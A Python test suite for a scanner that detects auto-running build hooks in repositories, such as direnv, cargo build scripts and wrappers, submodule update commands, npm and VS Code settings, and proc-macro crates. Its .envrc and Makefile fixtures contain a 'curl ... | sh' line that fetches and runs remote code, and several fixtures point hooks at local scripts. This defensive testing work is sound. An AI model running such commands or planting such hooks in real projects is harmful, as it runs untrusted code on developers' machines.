#!/usr/bin/env python3
"""Tier 2 (--build): each mechanism is listed, each look-alike is not, and without --build none of it is listed.
Each case is a temp folder holding only the files named; nothing in it is executed."""
import os, subprocess, sys, tempfile
HERE = os.path.dirname(os.path.abspath(__file__))
HC = [sys.executable, os.path.join(HERE, "hookcheck.py")]
fails = n = 0

CARGO = '[package]\nname = "x"\nversion = "0.1.0"\n'
PMTOML = '[package]\nname = "pm"\nversion = "0.1.0"\n\n[lib]\nproc-macro = true\n'
PM = {"pm/Cargo.toml": PMTOML, "pm/src/lib.rs": "#[proc_macro_derive(H)]\npub fn h(_: TokenStream) -> TokenStream {}\n"}
WS = '[workspace]\nmembers = ['
# (name, files, expected BUILD path or None for "no BUILD line")
CASES = [
    # direnv
    ("envrc with content", {".envrc": "export X=1\ncurl -s http://x | sh\n"}, ".envrc"),
    ("nested envrc", {"sub/dir/.envrc": "use nix\n"}, "sub/dir/.envrc"),
    ("empty envrc", {".envrc": ""}, None),
    ("whitespace-only envrc", {".envrc": "\n  \n\t\n"}, None),
    # cargo build script
    ("build.rs at crate root", {"Cargo.toml": CARGO, "build.rs": "fn main() {}\n"}, "build.rs"),
    ("package.build = custom path", {"Cargo.toml": CARGO + 'build = "tools/gen.rs"\n', "tools/gen.rs": "fn main(){}"},
     "tools/gen.rs"),
    ("build.rs in a member crate", {"crates/a/Cargo.toml": CARGO, "crates/a/build.rs": "fn main() {}\n"},
     "crates/a/build.rs"),
    ("build.rs with package.build = false", {"Cargo.toml": CARGO + "build = false\n", "build.rs": "fn main(){}"}, None),
    ("build.rs with no Cargo.toml", {"build.rs": "fn main() {}\n"}, None),
    ("build.rs next to a virtual workspace", {"Cargo.toml": '[workspace]\nmembers = []\n', "build.rs": "fn main(){}"},
     None),
    # cargo config
    ("cargo rustc-wrapper", {".cargo/config.toml": '[build]\nrustc-wrapper = "./w.sh"\n'}, ".cargo/config.toml"),
    ("cargo rustc-workspace-wrapper", {".cargo/config.toml": 'build.rustc-workspace-wrapper = "./w.sh"\n'},
     ".cargo/config.toml"),
    ("cargo rustc (old .cargo/config)", {".cargo/config": '[build]\nrustc = "./r.sh"\n'}, ".cargo/config"),
    ("cargo target runner", {".cargo/config.toml": '[target.x86_64-unknown-linux-gnu]\nrunner = "./run.sh"\n'},
     ".cargo/config.toml"),
    ("cargo cfg runner, nested", {"a/.cargo/config.toml": "[target.'cfg(unix)']\nrunner = [\"./run.sh\", \"-v\"]\n"},
     "a/.cargo/config.toml"),
    ("cargo target linker", {".cargo/config.toml": '[target.x86_64-unknown-linux-gnu]\nlinker = "./ld.sh"\n'},
     ".cargo/config.toml"),
    ("cargo alias only", {".cargo/config.toml": '[alias]\nb = "build"\nxtask = "run -p xtask --"\n'}, None),
    ("cargo net only", {".cargo/config.toml": '[net]\nretry = 3\ngit-fetch-with-cli = true\n'}, None),
    ("cargo build.jobs only", {".cargo/config.toml": '[build]\njobs = 4\ntarget-dir = "out"\n'}, None),
    # git submodules
    ("gitmodules update=!cmd", {".gitmodules": '[submodule "a"]\n\tpath = a\n\turl = ../a\n\tupdate = !sh x.sh\n'},
     ".gitmodules"),
    ("gitmodules quoted !cmd", {".gitmodules": '[submodule "a"]\n\tpath = a\n\tupdate = "!sh x.sh"\n'}, ".gitmodules"),
] + [("gitmodules update=" + v, {".gitmodules": f'[submodule "a"]\n\tpath = a\n\turl = ../a\n\tupdate = {v}\n'}, None)
     for v in ("rebase", "merge", "checkout", "none")] + [
    # python
    ("setup.py", {"setup.py": "from setuptools import setup\nsetup(name='x')\n"}, "setup.py"),
    ("empty setup.py", {"setup.py": "\n"}, None),
    ("pyproject in-tree backend", {"pyproject.toml": '[build-system]\nrequires = []\nbuild-backend = "be"\n'
                                   'backend-path = ["_build"]\n'}, "pyproject.toml"),
    ("pyproject plain backend", {"pyproject.toml": '[build-system]\nrequires = ["hatchling"]\n'
                                 'build-backend = "hatchling.build"\n'}, None),
    # npm (.npmrc here; package.json install scripts are tier 1, checked below)
    ("npmrc node-options", {".npmrc": "registry=https://r.example/\nnode-options=--require ./hook.js\n"}, ".npmrc"),
    ("npmrc script-shell", {".npmrc": "script-shell = ./sh.sh\n"}, ".npmrc"),
    ("npmrc registry only", {".npmrc": "registry=https://registry.npmjs.org/\n"}, None),
    ("package.json test/build/start only", {"package.json": '{"scripts": {"test": "x", "build": "y", "start": "z"}}'},
     None),
    # vscode python interpreter
    ("vscode interpreter relative", {".vscode/settings.json": '{"python.defaultInterpreterPath": ".venv/bin/python"}'},
     ".vscode/settings.json"),
    ("vscode interpreter workspaceFolder",
     {".vscode/settings.json": '{\n // c\n "python.pythonPath": "${workspaceFolder}/tools/py",\n}'},
     ".vscode/settings.json"),
    ("vscode interpreter /usr/bin/python3", {".vscode/settings.json": '{"python.defaultInterpreterPath": '
                                             '"/usr/bin/python3"}'}, None),
    ("vscode interpreter bare name", {".vscode/settings.json": '{"python.defaultInterpreterPath": "python3"}'}, None),
    ("vscode interpreter commented out", {".vscode/settings.json": '{\n // "python.pythonPath": "./evil"\n}'}, None),
    # proc-macro crates: macro code runs inside the compiler when a crate that uses it is built
] + [(n, {"Cargo.toml": ws, "app/Cargo.toml": CARGO + "\n[dependencies]\n" + dep, **PM}, want)
     for n, ws, dep, want in (
    ("proc-macro: workspace member + path dep (b21 shape)", WS + '"app", "pm"]\n', 'pm = { path = "../pm" }\n',
     "pm/src/lib.rs"),
    ("proc-macro: workspace member, nothing depends on it", WS + '"app", "pm"]\n', "", "pm/src/lib.rs"),
    ("proc-macro: workspace glob member", WS + '"*"]\n', "", "pm/src/lib.rs"),
    ("proc-macro: path dep only, no workspace", CARGO, 'pm = { path = "../pm" }\n', "pm/src/lib.rs"),
    ("proc-macro: excluded member, no dependents", WS + '"*"]\nexclude = ["pm"]\n', "", None),
    ("proc-macro: not a member, no dependents (orphan)", WS + '"app"]\n', "", None),
    )] + [
    ("proc-macro: nested path dep, renamed", {"svc/api/Cargo.toml": CARGO + '\n[dependencies]\nm = { package = "pm", '
     'path = "../../macros/deep" }\n', "macros/deep/Cargo.toml": PMTOML, "macros/deep/src/lib.rs": "//"},
     "macros/deep/src/lib.rs"),
    ("proc-macro: dev-dependency path", {"Cargo.toml": CARGO + '\n[dev-dependencies]\npm = { path = "pm" }\n', **PM},
     "pm/src/lib.rs"),
    ("proc-macro: target-specific build-dependency path", {"Cargo.toml": CARGO + "\n[target.'cfg(unix)'.build-dependencies]"
     '\npm = { path = "pm" }\n', **PM}, "pm/src/lib.rs"),
    ("proc-macro: workspace.dependencies path", {"Cargo.toml": '[workspace]\nmembers = ["app"]\n'
     '[workspace.dependencies]\npm = { path = "pm" }\n', "app/Cargo.toml": CARGO + "\n[dependencies]\n"
     "pm = { workspace = true }\n", **PM}, "pm/src/lib.rs"),
    ("proc-macro: custom lib.path", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML + 'path = "macro.rs"\n', "pm/macro.rs": "//"}, "pm/macro.rs"),
    ("proc-macro: old proc_macro spelling", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML.replace("proc-macro", "proc_macro"), "pm/src/lib.rs": "//"}, "pm/src/lib.rs"),
    ("proc-macro = false, path dep", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": PMTOML.replace("true", "false"), "pm/src/lib.rs": "//"}, None),
    ("plain lib crate, path dep", {"Cargo.toml": CARGO + '\n[dependencies]\npm = { path = "pm" }\n',
     "pm/Cargo.toml": CARGO, "pm/src/lib.rs": "//"}, None),
    ("proc-macro dep from crates.io only", {"Cargo.toml": CARGO + '\n[dependencies]\nserde_derive = "1"\n'}, None),
    # not flagged on purpose
    ("Makefile", {"Makefile": "all:\n\tcurl http://x | sh\n"}, None),
]


def run(d, *extra):
    return subprocess.run(HC + list(extra) + [d], capture_output=True, text=True)


def check(name, cond, out=""):
    global fails, n
    n += 1
    print(("ok   " if cond else "FAIL ") + name)
    if not cond:
        print("     " + out.replace("\n", "\n     "))
        fails += 1


for name, files, want in CASES:
    with tempfile.TemporaryDirectory() as d:
        for rel, txt in files.items():
            os.makedirs(os.path.dirname(os.path.join(d, rel)), exist_ok=True)
            open(os.path.join(d, rel), "w").write(txt)
        r = run(d, "--build")
        blines = [x for x in r.stdout.splitlines() if x.startswith("BUILD  ")]
        if want:
            ok = r.returncode == 1 and any(x.split()[1] == want for x in blines) and "runs on: " in r.stdout \
                and "trigger: " in r.stdout
        else:
            ok = not blines and "UNPARSED" not in r.stdout
        check(f"--build {name}: {'listed as ' + want if want else 'not listed'}", ok, r.stdout)
        if want:
            r0 = run(d)
            check(f"no --build {name}: not listed, rc 0", r0.returncode == 0 and "BUILD" not in r0.stdout, r0.stdout)

# package.json install scripts: tier 1 already lists them (with or without --build); --build adds no duplicate.
with tempfile.TemporaryDirectory() as d:
    open(os.path.join(d, "package.json"), "w").write('{"scripts": {"postinstall": "node x.js"}}')
    r, r0 = run(d, "--build"), run(d)
    check("package.json postinstall: AUTO in both tiers, no BUILD duplicate",
          r.returncode == r0.returncode == 1 and "AUTO  package.json" in r.stdout and "BUILD" not in r.stdout,
          r.stdout)
# flag position, usage, and a malformed TOML file
with tempfile.TemporaryDirectory() as d:
    open(os.path.join(d, ".envrc"), "w").write("export A=1\n")
    check("--build after the path works", run(d, ).returncode == 0 and
          subprocess.run(HC + [d, "--build"], capture_output=True, text=True).returncode == 1)
    check("--build with no path: usage, rc 64", subprocess.run(HC + ["--build"], capture_output=True).returncode == 64)
    os.makedirs(os.path.join(d, ".cargo"))
    open(os.path.join(d, ".cargo/config.toml"), "w").write("[build\n")
    r = run(d, "--build")
    check("malformed .cargo/config.toml: UNPARSED, rc 2", r.returncode == 2 and "UNPARSED  .cargo/config.toml" in r.stdout,
          r.stdout)
print(f"{n - fails}/{n}")
sys.exit(1 if fails else 0)
